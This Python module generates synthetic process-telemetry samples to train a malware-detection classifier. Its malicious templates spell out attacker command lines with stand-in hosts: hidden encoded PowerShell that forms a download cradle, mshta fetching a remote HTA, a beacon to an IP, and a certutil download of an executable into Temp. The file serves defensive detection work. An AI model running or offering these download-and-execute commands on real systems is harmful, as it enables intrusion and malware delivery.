"""Realistic synthetic telemetry windows for offline Tier 1 training.

Windows are scored by the same extractor used at serve time so the model
never trains on a different feature definition than production.
"""

from __future__ import annotations

from typing import Any

import numpy as np

from features import extract_features


def _window(
    *,
    image_name: str,
    image_path: str,
    command_line: str,
    is_signed: bool,
    signer_name: str | None,
    integrity_level: str,
    lineage: list[str],
    parent_image_name: str,
    child_processes_spawned: int,
    files_modified_count: int,
    files_renamed_count: int,
    avg_written_file_entropy: float,
    unique_external_ips: int,
    dns_domain: str | None,
    seen_in_7day_baseline: bool,
    domain_seen_in_baseline: bool,
) -> dict[str, Any]:
    return {
        "process": {
            "pid": 4000,
            "ppid": 1200,
            "image_name": image_name,
            "image_path": image_path,
            "command_line": command_line,
            "is_signed": is_signed,
            "signer_name": signer_name,
            "integrity_level": integrity_level,
            "lineage": lineage,
        },
        "parent_image_name": parent_image_name,
        "metrics_window_60s": {
            "child_processes_spawned": child_processes_spawned,
            "files_modified_count": files_modified_count,
            "files_renamed_count": files_renamed_count,
            "avg_written_file_entropy": avg_written_file_entropy,
            "unique_external_ips": unique_external_ips,
            "outbound_bytes_total": unique_external_ips * 800,
        },
        "network_detail": {"dns_domain": dns_domain} if dns_domain else None,
        "baseline": {
            "seen_in_7day_baseline": seen_in_7day_baseline,
            "domain_seen_in_baseline": domain_seen_in_baseline,
        },
    }


BENIGN_TEMPLATES = [
    dict(
        image_name="notepad.exe",
        image_path=r"C:\Windows\System32\notepad.exe",
        command_line=r"C:\Windows\System32\notepad.exe C:\Users\Public\notes.txt",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "notepad.exe"],
        parent_image_name="explorer.exe",
        dns_domain=None,
    ),
    dict(
        image_name="chrome.exe",
        image_path=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        command_line=r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer',
        is_signed=True,
        signer_name="Google LLC",
        integrity_level="medium",
        lineage=["explorer.exe", "chrome.exe"],
        parent_image_name="explorer.exe",
        dns_domain="clients2.google.com",
    ),
    dict(
        image_name="msedge.exe",
        image_path=r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
        command_line=r'"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"',
        is_signed=True,
        signer_name="Microsoft Corporation",
        integrity_level="medium",
        lineage=["explorer.exe", "msedge.exe"],
        parent_image_name="explorer.exe",
        dns_domain="www.bing.com",
    ),
    dict(
        image_name="explorer.exe",
        image_path=r"C:\Windows\explorer.exe",
        command_line=r"C:\Windows\Explorer.EXE",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe"],
        parent_image_name="",
        dns_domain=None,
    ),
    dict(
        image_name="winword.exe",
        image_path=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        command_line=r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n',
        is_signed=True,
        signer_name="Microsoft Corporation",
        integrity_level="medium",
        lineage=["explorer.exe", "winword.exe"],
        parent_image_name="explorer.exe",
        dns_domain=None,
    ),
    dict(
        image_name="powershell.exe",
        image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -NoProfile -Command Get-Date",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "powershell.exe"],
        parent_image_name="explorer.exe",
        dns_domain=None,
    ),
    dict(
        image_name="cmd.exe",
        image_path=r"C:\Windows\System32\cmd.exe",
        command_line=r"C:\Windows\System32\cmd.exe /c dir",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "cmd.exe"],
        parent_image_name="explorer.exe",
        dns_domain=None,
    ),
    dict(
        image_name="svchost.exe",
        image_path=r"C:\Windows\System32\svchost.exe",
        command_line=r"C:\Windows\System32\svchost.exe -k netsvcs -p",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="system",
        lineage=["services.exe", "svchost.exe"],
        parent_image_name="services.exe",
        dns_domain="time.windows.com",
    ),
]


MALICIOUS_TEMPLATES = [
    dict(
        image_name="locker.exe",
        image_path=r"C:\Users\user\AppData\Local\Temp\locker.exe",
        command_line=r"C:\Users\user\AppData\Local\Temp\locker.exe --encrypt C:\Users\user\Documents",
        is_signed=False,
        signer_name=None,
        integrity_level="medium",
        lineage=["explorer.exe", "locker.exe"],
        parent_image_name="explorer.exe",
        dns_domain="cdn-update-check.example",
        burst=True,
    ),
    dict(
        image_name="powershell.exe",
        image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line=(
            "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand "
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
        ),
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "cmd.exe", "powershell.exe"],
        parent_image_name="cmd.exe",
        dns_domain="pastebin-mirror.example",
        burst=False,
    ),
    dict(
        image_name="mshta.exe",
        image_path=r"C:\Windows\System32\mshta.exe",
        command_line=r"mshta.exe https://cdn-docs.example/invoice.hta",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "outlook.exe", "winword.exe", "mshta.exe"],
        parent_image_name="winword.exe",
        dns_domain="cdn-docs.example",
        burst=False,
    ),
    dict(
        image_name="svchost_update.exe",
        image_path=r"C:\Users\user\AppData\Local\Temp\svchost_update.exe",
        command_line=r"C:\Users\user\AppData\Local\Temp\svchost_update.exe --beacon https://198.51.100.77/status",
        is_signed=False,
        signer_name=None,
        integrity_level="medium",
        lineage=["explorer.exe", "svchost_update.exe"],
        parent_image_name="explorer.exe",
        dns_domain="status-check-cdn.example",
        burst=False,
    ),
    dict(
        image_name="powershell.exe",
        image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "winword.exe", "powershell.exe"],
        parent_image_name="winword.exe",
        dns_domain="office-cdn-check.example",
        burst=False,
    ),
    dict(
        image_name="certutil.exe",
        image_path=r"C:\Windows\System32\certutil.exe",
        command_line=r"certutil.exe -urlcache -split -f https://198.51.100.20/a.exe C:\Users\user\AppData\Local\Temp\a.exe",
        is_signed=True,
        signer_name="Microsoft Windows",
        integrity_level="medium",
        lineage=["explorer.exe", "cmd.exe", "certutil.exe"],
        parent_image_name="cmd.exe",
        dns_domain=None,
        burst=False,
    ),
]


def _jitter_metrics(rng: np.random.Generator, malicious: bool, burst: bool) -> dict[str, Any]:
    if malicious and burst:
        return dict(
            child_processes_spawned=int(rng.integers(0, 4)),
            files_modified_count=int(rng.integers(80, 240)),
            files_renamed_count=int(rng.integers(60, 220)),
            avg_written_file_entropy=float(rng.uniform(7.3, 7.95)),
            unique_external_ips=int(rng.integers(0, 3)),
        )
    if malicious:
        return dict(
            child_processes_spawned=int(rng.integers(0, 5)),
            files_modified_count=int(rng.integers(0, 12)),
            files_renamed_count=int(rng.integers(0, 3)),
            avg_written_file_entropy=float(rng.uniform(3.5, 6.8)),
            unique_external_ips=int(rng.integers(1, 6)),
        )
    return dict(
        child_processes_spawned=int(rng.integers(0, 3)),
        files_modified_count=int(rng.integers(0, 8)),
        files_renamed_count=int(rng.integers(0, 2)),
        avg_written_file_entropy=float(rng.uniform(2.0, 5.5)),
        unique_external_ips=int(rng.integers(0, 3)),
    )


def synthesize_labeled_windows(
    n_samples: int = 20000, seed: int = 42
) -> tuple[list[dict[str, Any]], np.ndarray]:
    rng = np.random.default_rng(seed)
    n_benign = int(n_samples * 0.85)
    n_mal = n_samples - n_benign
    windows: list[dict[str, Any]] = []
    labels: list[int] = []

    for _ in range(n_benign):
        template = dict(BENIGN_TEMPLATES[int(rng.integers(0, len(BENIGN_TEMPLATES)))])
        metrics = _jitter_metrics(rng, malicious=False, burst=False)
        windows.append(
            _window(
                **template,
                **metrics,
                seen_in_7day_baseline=bool(rng.random() > 0.08),
                domain_seen_in_baseline=bool(rng.random() > 0.10),
            )
        )
        labels.append(0)

    for _ in range(n_mal):
        template = dict(MALICIOUS_TEMPLATES[int(rng.integers(0, len(MALICIOUS_TEMPLATES)))])
        burst = bool(template.pop("burst"))
        metrics = _jitter_metrics(rng, malicious=True, burst=burst)
        windows.append(
            _window(
                **template,
                **metrics,
                seen_in_7day_baseline=bool(rng.random() > 0.85),
                domain_seen_in_baseline=bool(rng.random() > 0.90),
            )
        )
        labels.append(1)

    return windows, np.asarray(labels, dtype=np.int32)


def windows_to_matrix(windows: list[dict[str, Any]]) -> np.ndarray:
    rows = [extract_features(window) for window in windows]
    return np.asarray(rows, dtype=np.float32)
